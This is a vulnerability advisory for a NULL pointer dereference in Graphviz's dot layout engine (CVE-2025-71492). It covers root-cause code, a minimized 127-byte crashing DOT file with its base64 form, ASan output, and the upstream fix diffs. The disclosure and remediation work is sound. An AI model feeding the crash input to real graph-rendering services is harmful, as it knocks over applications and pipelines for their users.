# Graphviz: NULL Pointer Dereference in `set_ycoords()` with an Empty Rank

- **Advisory ID:** MCSAID-2025-028
- **CVE ID:** [CVE-2025-71492](https://www.cve.org/CVERecord?id=CVE-2025-71492)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** Medium (CVSS 5.5 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:N/I:N/A:H)
- **CVSS 4.0:** 6.8 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** NULL pointer dereference leading to denial of service
- **Current state:** Fix released by vendor in Graphviz 16.1.1
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-476: NULL Pointer Dereference](https://cwe.mitre.org/data/definitions/476.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.1 contains a NULL pointer dereference in the position phase of the `dot` layout engine. `set_ycoords()` (`lib/dotgen/position.c`) assigns the y coordinate of each rank relative to the first node of the rank below it, without checking that the rank below contains a node. Graphs in which clusters, `rank=same` constraints and labeled self-loops leave a rank empty cause a read through a NULL pointer.

A 127-byte DOT file is sufficient to crash `dot` and applications that lay out graphs through `libgvc`.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.1 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.1 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.1 as affected.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can crash the process. For the `dot` command line tool this aborts the rendering job; for applications that perform layout in-process through `libgvc`, the whole application terminates. The result is a denial of service. The fault is a read through a NULL pointer, so no memory corruption or information disclosure is expected from this issue.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The reproducer is 127 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

After computing the heights of all ranks, `set_ycoords()` walks the ranks from the last to the first and positions the leftmost node of each rank relative to the leftmost node of the rank below:

`lib/dotgen/position.c` ([Graphviz 16.1.0, lines 774–790](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/dotgen/position.c#L774-L790)):

```c
    /* make the initial assignment of ycoords to leftmost nodes by ranks */
    double maxht = 0;
    int r = GD_maxrank(g);
    ND_coord(rank[r].v[0]).y = rank[r].ht1;
    while (--r >= GD_minrank(g)) {
        const double d0 = rank[r + 1].pht2 + rank[r].pht1 + GD_ranksep(g); // prim node sep
        const double d1 = rank[r + 1].ht2 + rank[r].ht1 + CL_OFFSET; // cluster sep
        const double delta = fmax(d0, d1);
        if (rank[r].n > 0)      /* this may reflect some problem */
                ND_coord(rank[r].v[0]).y = ND_coord(rank[r + 1].v[0]).y + delta;
#ifdef DEBUG
        else
            fprintf(stderr, "dot set_ycoords: rank %d is empty\n",
                    rank[r].n);
#endif
        maxht = fmax(maxht, delta);
    }
```

The code checks that the current rank `r` is not empty (`rank[r].n > 0`, with the comment "this may reflect some problem"), but it dereferences `rank[r + 1].v[0]` unconditionally. If rank `r + 1` has no nodes, its first entry is NULL and `ND_coord(NULL)` is evaluated.

In the reproducer two nodes that belong to a cluster are also placed in a `rank=same` subgraph. They are removed from the cluster (`... was already in a rankset, deleted from cluster`), which leaves a rank without nodes.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_18.dot`, reported in [#2759](https://gitlab.com/graphviz/graphviz/-/issues/2759)):

```dot
digraph{0[0=0]0->0[label=0]{subgraph cluster{{0[0=0]}A00000000{Act000[0=0]}A	Act004->A00000000}}{Act000->Act004[0=0]rank=same}}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_18.dot <<'EOF'
ZGlncmFwaHswWzA9MF0wLT4wW2xhYmVsPTBde3N1YmdyYXBoIGNsdXN0ZXJ7ezBbMD0wXX1BMDAw
MDAwMDB7QWN0MDAwWzA9MF19QQlBY3QwMDQtPkEwMDAwMDAwMH19e0FjdDAwMC0+QWN0MDA0WzA9
MF1yYW5rPXNhbWV9fQ==
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_18.dot
```

### ASan output

```
Warning: Act000 was already in a rankset, deleted from cluster %1
Warning: Act004 was already in a rankset, deleted from cluster %1
AddressSanitizer:DEADLYSIGNAL
=================================================================
==2019141==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000010 (pc 0x63996fded6a6 bp 0x7ffd094703b0 sp 0x7ffd09470330 T0)
==2019141==The signal is caused by a READ memory access.
==2019141==Hint: address points to the zero page.
    #0 0x63996fded6a6 in set_ycoords /htp/graphviz/graphviz-git/lib/dotgen/position.c:776
    #1 0x63996fdf01c7 in dot_position /htp/graphviz/graphviz-git/lib/dotgen/position.c:129
    #2 0x63996fdb681c in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:319
    #3 0x63996fdb7896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #4 0x63996fdb7896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #5 0x63996feeb408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #6 0x63996fdb4834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #7 0x7125f6a2a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #8 0x7125f6a2a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #9 0x63996fdb4604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /htp/graphviz/graphviz-git/lib/dotgen/position.c:776 in set_ycoords
==2019141==ABORTING
```

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix skips the assignment when the rank below is empty:

```diff
--- a/lib/dotgen/position.c
+++ b/lib/dotgen/position.c
@@ -805,8 +805,11 @@ static void set_ycoords(graph_t * g)
 	const double d0 = rank[r + 1].pht2 + rank[r].pht1 + GD_ranksep(g); // prim node sep
 	const double d1 = rank[r + 1].ht2 + rank[r].ht1 + CL_OFFSET; // cluster sep
 	const double delta = fmax(d0, d1);
-	if (rank[r].n > 0)	/* this may reflect some problem */
-		ND_coord(rank[r].v[0]).y = ND_coord(rank[r + 1].v[0]).y + delta;
+	if (rank[r].n > 0) { // this may reflect some problem
+		if (rank[r + 1].v[0] != NULL) {
+		    ND_coord(rank[r].v[0]).y = ND_coord(rank[r + 1].v[0]).y + delta;
+		}
+	}
 #ifdef DEBUG
 	else
 	    fprintf(stderr, "dot set_ycoords: rank %d is empty\n",
```

A companion commit makes spline routing tolerate the same situation, where the rank above or below a node is empty:

```diff
--- a/lib/dotgen/dotsplines.c
+++ b/lib/dotgen/dotsplines.c
@@ -396,7 +396,7 @@ static int dot_splines_(graph_t *g, int normalize) {
       double sizey;
       n = agtail(e0);
       const int r = ND_rank(n);
-      if (r == GD_maxrank(g)) {
+      if (r == GD_maxrank(g) || GD_rank(g)[r + 1].v[0] == NULL) {
         if (r > 0 && GD_rank(g)[r - 1].v[0] != NULL) {
           sizey = ND_coord(GD_rank(g)[r - 1].v[0]).y - ND_coord(n).y;
         } else {
```

The 16.1.1 changelog lists it as: "A dot layout crash when dealing with empty ranks has been fixed. #2759".

- Upstream fix: [`9fca64d0fc90`](https://gitlab.com/graphviz/graphviz/-/commit/9fca64d0fc904c1b66a854a398220da51da7d73c) – dotgen set_ycoords: anticipate empty ranks
- Upstream fix: [`ca3353d80755`](https://gitlab.com/graphviz/graphviz/-/commit/ca3353d80755eaffa79722c58830781b904557f2) – dotgen dot_splines_: anticipate an empty rank above
- Released in [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1) (2026-11-08)

---

## Recommendations

- Upgrade to Graphviz 16.1.1 or later, or backport the upstream fix listed above.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2759)
- 2026-10-30 – Fixes committed upstream (`9fca64d0`, `ca3353d8`); issue #2759 closed
- 2026-11-08 – Graphviz 16.1.1 released with the fix
- 2026-12-17 – CVE-2025-71492 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2759 – AddressSanitizer: SEGV lib/dotgen/position.c:776 in set_ycoords](https://gitlab.com/graphviz/graphviz/-/issues/2759)
- Upstream fix: [dotgen set_ycoords: anticipate empty ranks](https://gitlab.com/graphviz/graphviz/-/commit/9fca64d0fc904c1b66a854a398220da51da7d73c)
- Upstream fix: [dotgen dot_splines_: anticipate an empty rank above](https://gitlab.com/graphviz/graphviz/-/commit/ca3353d80755eaffa79722c58830781b904557f2)
- Release: [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1)
- CVE record: [CVE-2025-71492](https://www.cve.org/CVERecord?id=CVE-2025-71492)
- VulnCheck advisory: [Graphviz before 16.1.1 NULL Pointer Dereference via set_ycoords Empty Rank](https://www.vulncheck.com/advisories/graphviz-before-16.1.1-null-pointer-dereference-via-set-ycoords-empty-rank)
- Marlink Cyber Security Advisory: [MCSAID-2025-028](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-028-graphviz-null-pointer-dereference-set-ycoords.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
